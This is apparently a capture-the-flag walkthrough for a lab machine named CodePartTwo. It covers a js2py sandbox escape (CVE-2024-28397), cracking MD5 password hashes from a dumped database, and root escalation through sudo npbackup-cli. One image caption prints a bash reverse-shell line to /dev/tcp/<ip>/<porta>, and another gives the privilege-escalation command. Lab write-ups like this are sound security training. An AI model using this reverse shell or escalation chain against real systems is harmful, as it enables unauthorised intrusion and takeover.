# CODEPARTTWO

Running an nmap scan we find 2 open ports, 22 with SSH and 80 with HTTP

![nmap -sVC -vv -oN scan.nmap 10.129.232.59](./immagini/1-scan.png)

On the website we see that we can download the source code of the web app and, inside requirements.txt, we find js2py version 0.74. Searching online we see that it is vulnerable to CVE-2024-28397, which lets us get a reference to a Python object and run arbitrary commands on the target, a sandbox escape

![](./immagini/2-website.png)\
![](./immagini/2-requirements.png)

After creating a user and logging in, we see an editor where we can write JavaScript code. In a GitHub repository I found a reverse shell to run but, first, let's listen on our machine

![](./immagini/3-code-rev-shell.png)\
![](./immagini/3-web-rev-shell.png)\
![](./immagini/3-rev-shell.png)

Inside the application we find a DB we can connect to and find 2 users with their password hashes

![sqlite users.db](./immagini/4-users-db.png)

We identify the hash type with hash-identifier and see that it is MD5

![hash-identifier](./immagini/5-hash-identifier.png)

At this point we can use hashcat to crack the hashes, saving the two <username>:<hash> in a file, and we find the password of the user marco

![hashcat -m 0 --username md5.hash (usr/share/wordlist/rockyou.txt)](./immagini/6-crack-hash.png)

We can use those credentials to log in with SSH and get the user flag

![](./immagini/7-user-flag.png)

With 'sudo -l' we see that we can run the command /usr/local/bin/npbackup-cli without a password. This command needs a configuration file (which we have in our home), an action to perform, for example a backup with the -b option, and it lets us run a command of our choice with --external-backend-binary

![sudo -l](./immagini/8-sudo-l.png)

So we create a simple file with a bash reverse shell

![#!/bin/bash /bin/bash -i & /dev/tcp/<ip>/<porta> 0>&1](./immagini/9-shell-script.png)

Now we listen on our Kali on the port chosen in the reverse shell and run the npbackup-cli command with sudo

![sudo /usr/local/bin/npbackup-cli -c npbackup.conf -b --external-backend-binary="/home/marco/shell.sh"](./immagini/10-run-rev-shell.png)

We get a shell as root and can grab the last flag

![](./immagini/11-root-flag.png)
